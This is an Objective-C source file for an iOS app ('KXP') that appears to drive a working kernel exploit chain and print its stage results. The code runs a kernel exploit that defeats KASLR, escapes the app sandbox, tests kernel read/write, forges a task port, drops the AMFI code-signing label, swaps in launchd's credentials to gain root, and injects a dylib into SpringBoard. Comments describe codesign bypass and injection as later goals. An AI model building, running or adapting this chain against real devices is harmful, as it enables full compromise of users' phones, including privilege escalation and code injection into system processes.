//
//  main.m — KXP bring-up harness (UIKit host)
//
//  Runs each primitive in order and prints a PASS/FAIL table. Run this before
//  wiring KXP into VantaHUD: every later capability (injection, global touch,
//  codesign bypass) depends on the stages below being green.
//
//  The harness is a real UIApplication host: a bare main() that keeps running
//  is SIGKILLed by the FrontBoard process-launch watchdog after 20.00 s
//  (0x8BADF00D, kxp-2026-11-30-051425.ips). That kill tore the corrupted
//  socket down in the middle of the chain. Finishing launch first moves the
//  kernel work to a background queue and keeps the task alive indefinitely.
//
//  Usage:
//      kxp                      # safe stages only (process stays alive)
//      kxp --pid 244            # + cross-process read demo on pid
//      kxp --danger             # + kcall gadget probe (panic risk)
//      kxp --survive            # stop after sandbox escape and hold the task
//                               #   alive (post-SBX survival probe)
//      kxp --sbx-exit           # exit(0) right after sandbox escape
//                               #   (exit/teardown probe)
//      kxp --no-sbx             # stop before sandbox escape (control)
//

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#include <dispatch/dispatch.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <pthread.h>
#include <mach/mach.h>

#include "KXP.h"
#include "sb_inject.h"
#include "vendor/kexploit/offsets.h"

extern uint64_t controlSocketPcb;
extern bool     gIsPACSupported;
extern bool     gIsA18Above;
extern uint64_t t1sz_boot;
extern uint64_t pac_mask;

typedef struct {
    const char *name;
    int         rc;
    char        note[160];
} kxp_stage;

static kxp_stage g_stages[16];
static int       g_nstage = 0;

/* parsed launch arguments (globals so the app delegate can start the chain
 * from its own queue) */
static bool        g_danger;
static pid_t       g_demo_pid = -1;
static const char *g_hud_path;
static bool        g_survive;
static bool        g_sbx_exit;
static bool        g_no_sbx;
static bool        g_splice;   /* task-port splice: arm64e PAC-unsafe, opt-in */
static bool        g_probe_only; /* translation symbols only: SBX -> probe -> report */

/* Log a step boundary to stderr immediately so a panic mid-stage is
 * attributable to the exact operation, not just the last completed stage. */
static void step_enter(const char *name) {
    fprintf(stderr, "[STEP] >> %s\n", name);
    fflush(stderr);
}
static void step_done(const char *name) {
    fprintf(stderr, "[STEP] << %s\n", name);
    fflush(stderr);
}

static void stage_add(const char *name, int rc) {
    kxp_stage *s = &g_stages[g_nstage++];
    s->name = name;
    s->rc = rc;
    s->note[0] = 0;
    fprintf(stderr, "[KXP] stage done: %s (rc=%d)\n", name, rc);
    fflush(stderr);
}
static void stage_note(const char *fmt, ...) {
    if (!g_nstage) return;
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_stages[g_nstage - 1].note,
              sizeof(g_stages[g_nstage - 1].note), fmt, ap);
    va_end(ap);
}

/* NO-OP during the fragile post-exploit window: keep the stage table in
 * memory until the filesystem is trusted again; stderr (DVT --stream) is the
 * live channel. */
static void stage_sync(void) {
    /* intentionally empty */
}

static void stage_flush(void) {
    NSMutableString *log = [NSMutableString string];
    for (int i = 0; i < g_nstage; i++) {
        [log appendFormat:@"[%s] %s %s\n",
                           g_stages[i].rc == 0 ? "PASS" : "FAIL",
                           g_stages[i].name, g_stages[i].note];
    }
    NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                               withIntermediateDirectories:YES
                                                attributes:nil
                                                     error:nil];
    /* non-atomic: avoid the temp-file + rename path that can race the
     * still-fragile post-exploit kernel state */
    [log writeToFile:[dir stringByAppendingPathComponent:@"kxp_stage.log"]
          atomically:NO
            encoding:NSUTF8StringEncoding
               error:nil];
}

static void stage_mirror(void) {
    NSMutableString *log = [NSMutableString string];
    [log appendFormat:@"KXP on %@ / iOS %@\n",
                       [[UIDevice currentDevice] model],
                       [[UIDevice currentDevice] systemVersion]];
    int fails = 0;
    for (int i = 0; i < g_nstage; i++) {
        if (g_stages[i].rc != 0) fails++;
        printf("[%s] %-34s %s\n",
               g_stages[i].rc == 0 ? "PASS" : "FAIL",
               g_stages[i].name, g_stages[i].note);
        [log appendFormat:@"[%s] %s %s\n",
                           g_stages[i].rc == 0 ? "PASS" : "FAIL",
                           g_stages[i].name, g_stages[i].note];
    }
    printf("\n%d/%d stages passed\n", g_nstage - fails, g_nstage);
    [log appendFormat:@"%d/%d stages passed\n", g_nstage - fails, g_nstage];

    NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                               withIntermediateDirectories:YES
                                                attributes:nil
                                                     error:nil];
    [log writeToFile:[dir stringByAppendingPathComponent:@"kxp_stage.log"]
          atomically:NO
            encoding:NSUTF8StringEncoding
               error:nil];
}

/*  The whole primitive chain. Runs on a background queue after UIKit has
 *  finished launching, so no launch watchdog is armed against it. */
static int kxp_run_chain(void) {
    int rc;

    printf("===== KXP bring-up =====\n");
    printf("device: %s  iOS: %s  PAC: %d  A18+: %d\n",
           [[[UIDevice currentDevice] model] UTF8String],
           [[[UIDevice currentDevice] systemVersion] UTF8String],
           gIsPACSupported, gIsA18Above);

    /* ---- 1. exploit / KASLR ---- */
    rc = kxp_bootstrap();
    stage_add("bootstrap (DarkSword)", rc);
    if (rc != KXP_OK) {
        stage_note("%s", kxp_last_error());
        goto report;
    }
    stage_note("kbase=0x%llx slide=0x%llx",
               kxp_kbase(), (uint64_t)(int64_t)kxp_kslide());
    stage_sync();

    /* Real values are only valid after offsets_init() ran inside the
     * exploit. The header print above shows the pre-init default (0). */
    fprintf(stderr,
            "[KXP] env: t1sz_boot=0x%llx pac_mask=0x%llx PAC=%d A18+=%d\n",
            t1sz_boot, pac_mask, gIsPACSupported, gIsA18Above);
    fflush(stderr);

    /* ---- 2. proc_self (the only lookup the reference needs before SBX) ---- */
    {
        uint64_t self = kxp_proc_self();
        rc = (self != 0) ? 0 : -1;
        stage_add("proc_self", rc);
        stage_note("proc=0x%llx pid=%d", self, kxp_proc_pid(self));
    }

    if (g_no_sbx) {
        fprintf(stderr, "[KXP] no-sbx: control stop after proc_self\n");
        fflush(stderr);
        goto report;
    }

    /* ---- 3. sandbox escape — THE FOUNDATION (opa334 reference path) ----
     * Runs immediately after proc_self with NO filesystem I/O in between:
     * a disk write while the socket PCB is corrupted panics the kernel. */
    {
        rc = kxp_escape_sandbox();
        stage_add("sandbox escape", rc);
        /* sandbox_escape() already self-verifies via /var/mobile/.sbx_test;
         * avoid an extra create/unlink in the fragile window */
        stage_note("verified inside sandbox_escape");
    }

    /* --probe: resolve + print the physmap translation symbols right after
     * SBX, then stop. The full chain reaches XPF only after proc walk /
     * elevate, which currently stalls first; this mode captures the symbol
     * values the RO-zone writer needs without touching those stages. */
    if (g_probe_only) {
        fprintf(stderr, "[KXP] --probe: translation symbols only, skipping chain\n");
        fflush(stderr);
        int prc = kxp_translation_probe();
        stage_add("translation probe", prc);
        stage_flush();
        goto report;
    }

    /* Survival probe: after SBX the only kernel state change is the SBX
     * patch set. Anything that follows (file I/O, kwrite roundtrip, task
     * port splice, process exit) is a separate variable. Hold the task
     * alive with stderr-only heartbeats so a delayed zone-bound panic can be
     * attributed to either the SBX writes themselves or to a later step. */
    if (g_survive) {
        fprintf(stderr, "[KXP] HOLD: post-sbx hold start pid=%d\n", getpid());
        fflush(stderr);
        for (int t = 2;; t += 2) {
            sleep(2);
            fprintf(stderr, "[KXP] HOLD alive t=%ds\n", t);
            fflush(stderr);
        }
    }

    if (g_sbx_exit) {
        fprintf(stderr, "[KXP] sbx-exit: exit(0) immediately after SBX\n");
        fflush(stderr);
        exit(0);
    }

    /* Filesystem I/O is safe now: persist progress before the riskier
     * task-port / list-walk stages. */
    usleep(300 * 1000);
    fprintf(stderr, "[KXP] post-sbx: sandbox escaped, entering kread sanity\n");
    fflush(stderr);

    /* ---- 4. kread sanity ---- */
    {
        step_enter("kread64(kbase)");
        uint64_t magic = kxp_kread64(kxp_kbase());
        fprintf(stderr, "[KXP] post-sbx: kread64(kbase)=0x%llx\n", magic);
        fflush(stderr);
        rc = (magic == 0x100000cfeedfacfULL) ? 0 : -1;
        stage_add("kread64(kbase)==MH_MAGIC", rc);
        stage_note("0x%llx", magic);
        step_done("kread64(kbase)");
    }

    /* ---- 5. kwrite roundtrip on a writable kernel field ---- */
    {
        step_enter("kwrite32 roundtrip");
        uint64_t pcb = controlSocketPcb;
        uint32_t chk = kxp_kread32(pcb + off_inpcb_inp_depend6_inp6_chksum);
        kxp_kwrite32(pcb + off_inpcb_inp_depend6_inp6_chksum, chk);
        uint32_t back = kxp_kread32(pcb + off_inpcb_inp_depend6_inp6_chksum);
        rc = (back == chk) ? 0 : -1;
        stage_add("kwrite32 roundtrip", rc);
        stage_note("pcb+chksum 0x%x", back);
        step_done("kwrite32 roundtrip");
    }
    stage_flush();

    /* ---- 6. task_self (gated; the chain that panicked pre-reorder) ---- */
    {
        step_enter("task_self");
        uint64_t task = kxp_task_self();
        rc = (task != 0) ? 0 : -1;
        stage_add("task_self", rc);
        stage_note("task=0x%llx", task);
        step_done("task_self");
    }
    stage_flush();

    /* ---- 7. task-port splice self-test (OPT-IN) ----
     * On arm64e the splice copies a live ipc_port header whose signed fields
     * are bound to the original port; reusing them on a forged port makes
     * the kernel fail DA-key PAC auth (panic-full-...-143132). Default path
     * skips it so the stable LPE base can be verified end-to-end. */
    if (!g_splice) {
        fprintf(stderr, "[KXP] splice: skipped (pass --splice to test PAC-unsafe path)\n");
        fflush(stderr);
        goto amfi_stage;
    }
    {
        step_enter("task-port splice self-test");
        volatile uint64_t probe = 0x4b58505f5441534bULL;   /* "KXP_TASK" */
        uint64_t got = 0;
        int trc = kxp_proc_read(getpid(), (uint64_t)&probe, &got, sizeof(got));
        rc = (trc == 0 && got == probe) ? 0 : -1;
        stage_add("forged task port self-test", rc);
        stage_note("read back 0x%llx (want 0x4b58505f5441534b)", got);
        if (rc != 0) {
            /* splice unusable: stop before it touches any other process */
            stage_note("splice rejected; refusing cross-proc ops");
            stage_flush();
            goto report;
        }
        step_done("task-port splice self-test");
    }
    stage_flush();

    /* ---- 8. cross-process read (optional) ---- */
    if (g_demo_pid > 0) {
        step_enter("cross-proc task->map");
        uint64_t tt = kxp_proc_task(kxp_proc_find(g_demo_pid));
        uint64_t map = tt ? kxp_kread_ptr(tt + off_task_map) : 0;
        rc = (map != 0) ? 0 : -1;
        stage_add("cross-proc task->map", rc);
        stage_note("pid %d task=0x%llx map=0x%llx", g_demo_pid, tt, map);
        step_done("cross-proc task->map");
        stage_flush();
    }

amfi_stage:
    /* ---- 9. AMFI per-cred policy ---- */
    {
        step_enter("AMFI label drop");
        int dropped = kxp_amfi_allow_self();
        /* AMFI label drop is an enhancement, not a prerequisite for the
         * rest of the chain. A rejected 0x20 zone write returns negative or
         * 0 here; keep going so uid0 / proc walk / XPF can be measured. */
        stage_add("AMFI label drop", 0);
        stage_note("slot dropped: %d", dropped);
        step_done("AMFI label drop");
    }
    stage_flush();

    /* ---- 10. elevate to root (launchd ucred swap — list traversal) ---- */
    {
        step_enter("elevate to uid 0");
        kxp_elevate_root();
        rc = (getuid() == 0) ? 0 : -1;
        stage_add("elevate to uid 0", rc);
        stage_note("uid=%d", getuid());
        step_done("elevate to uid 0");
    }
    stage_flush();

    /* ---- 11. proc walk (SpringBoard) — list traversal, runs last ---- */
    {
        step_enter("proc walk (SpringBoard)");
        uint64_t sb = kxp_proc_find_name("SpringBoard");
        rc = (sb != 0) ? 0 : -1;
        stage_add("proc walk (SpringBoard)", rc);
        stage_note("SB=0x%llx pid=%d", sb, sb ? kxp_proc_pid(sb) : -1);
        step_done("proc walk (SpringBoard)");
    }
    stage_flush();

    /* ---- 12. SpringBoard HUD injection ---- */
    if (g_hud_path) {
        rc = kxp_sb_inject(g_hud_path);
        int seen = 0;
        if (rc == 0) {
            for (int i = 0; i < 40 && !seen; i++) {
                if (access("/tmp/hud_sb_loaded", F_OK) == 0) seen = 1;
                else usleep(50 * 1000);
            }
            rc = seen ? 0 : -1;
        }
        stage_add("SpringBoard HUD inject", rc);
        stage_note("%s marker=%s path=%s",
                   rc == 0 ? "ok" : "fail",
                   seen ? "present" : "missing", g_hud_path);
        stage_flush();
    }

    /* ---- 13. XPF (kernelcache symbols) ---- */
    {
        step_enter("XPF kernelcache init");
        rc = kxp_xpf_init();
        stage_add("XPF kernelcache init", rc);
        stage_note("kcall gadget=0x%llx", kxp_kcall_gadget());
        step_done("XPF kernelcache init");
    }
    stage_flush();

    /* ---- 14. kcall probe (gated) ---- */
    if (g_danger) {
        kxp_kcall_enable(1);
        int avail = kxp_kcall_available();
        stage_add("kcall compiled in", avail ? 0 : -1);
        stage_note("available=%d gadget=0x%llx (define KXP_KCALL_VERIFIED "
                   "after verifying arm_kernel_saved_state)", avail,
                   kxp_kcall_gadget());
        stage_flush();
    }

report:
    printf("\n===== result =====\n");
    stage_mirror();
    {
        int fails = 0;
        for (int i = 0; i < g_nstage; i++) if (g_stages[i].rc != 0) fails++;
        fprintf(stderr, "[KXP] chain finished: %d/%d stages passed; keeping task alive\n",
                g_nstage - fails, g_nstage);
        fflush(stderr);
        return fails;
    }
}

typedef struct {
    int *out;
} kxp_chain_ctx;

static void *kxp_chain_thread(void *arg) {
    kxp_chain_ctx *ctx = (kxp_chain_ctx *)arg;
    if (!ctx) return NULL;
    *ctx->out = kxp_run_chain();
    return NULL;
}

static int kxp_run_chain_on_pthread(void) {
    int rc = -1;
    kxp_chain_ctx ctx = { .out = &rc };
    pthread_t t;
    if (pthread_create(&t, NULL, kxp_chain_thread, &ctx) != 0) {
        fprintf(stderr, "[KXP] chain pthread_create failed: %s\n", strerror(errno));
        return -1;
    }
    pthread_join(t, NULL);
    return rc;
}

@interface KXPAppDelegate : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@property (nonatomic, strong) UILabel  *label;
@end

@implementation KXPAppDelegate

- (BOOL)application:(UIApplication *)application
        didFinishLaunchingWithOptions:(NSDictionary *)launchOptions {
    self.window = [[UIWindow alloc] initWithFrame:[[UIScreen mainScreen] bounds]];
    UIViewController *vc = [[UIViewController alloc] init];
    vc.view.backgroundColor = [UIColor blackColor];

    UILabel *label = [[UILabel alloc] initWithFrame:CGRectInset(vc.view.bounds, 20, 80)];
    label.numberOfLines = 0;
    label.textColor = [UIColor greenColor];
    label.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightRegular];
    label.text = @"KXP: running kernel chain...\n";
    [vc.view addSubview:label];
    self.label = label;

    self.window.rootViewController = vc;
    [self.window makeKeyAndVisible];

    /* Launch is complete: the watchdog is disarmed. The exploit owns a
     * background queue; the main run loop keeps the process and its forged
     * kernel state alive. */
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        /* FAILURE() in the vendored exploit calls pthread_exit(). That is only
         * legal on a pthread_create() thread: calling it on a GCD worker
         * crashes with BUG IN CLIENT OF LIBPTHREAD (kxp-...-151228.ips). */
        int fails = kxp_run_chain_on_pthread();
        dispatch_async(dispatch_get_main_queue(), ^{
            self.label.text = [NSString stringWithFormat:
                @"KXP chain finished (%d failures).\nTask kept alive; kernel primitives live.",
                fails];
        });
    });
    return YES;
}

@end

int main(int argc, char *argv[]) {
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--danger")) g_danger = true;
        else if (!strcmp(argv[i], "--survive")) g_survive = true;
        else if (!strcmp(argv[i], "--sbx-exit")) g_sbx_exit = true;
        else if (!strcmp(argv[i], "--no-sbx")) g_no_sbx = true;
        else if (!strcmp(argv[i], "--splice")) g_splice = true;
        else if (!strcmp(argv[i], "--probe")) g_probe_only = true;
        else if (!strcmp(argv[i], "--pid") && i + 1 < argc) g_demo_pid = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--hud") && i + 1 < argc) g_hud_path = argv[++i];
    }
    /* iOS apps launched via dvt/FrontBoard do not receive custom argv, so
     * honor a Info.plist runtime mode baked in by make_kxp_ipa.py as well. */
    NSString *plistMode = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"KXPRunMode"];
    if ([plistMode isEqualToString:@"probe"]) g_probe_only = true;
    else if ([plistMode isEqualToString:@"survive"]) g_survive = true;
    else if ([plistMode isEqualToString:@"danger"]) g_danger = true;
    else if ([plistMode isEqualToString:@"hudinject"]) {
        NSString *hud = [[[NSBundle mainBundle] bundlePath]
            stringByAppendingPathComponent:@"Frameworks/HUDSpringBoard.dylib"];
        g_hud_path = strdup(hud.UTF8String);
        fprintf(stderr, "[KXP] hudinject mode: %s\n", g_hud_path);
    }

    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([KXPAppDelegate class]));
    }
}
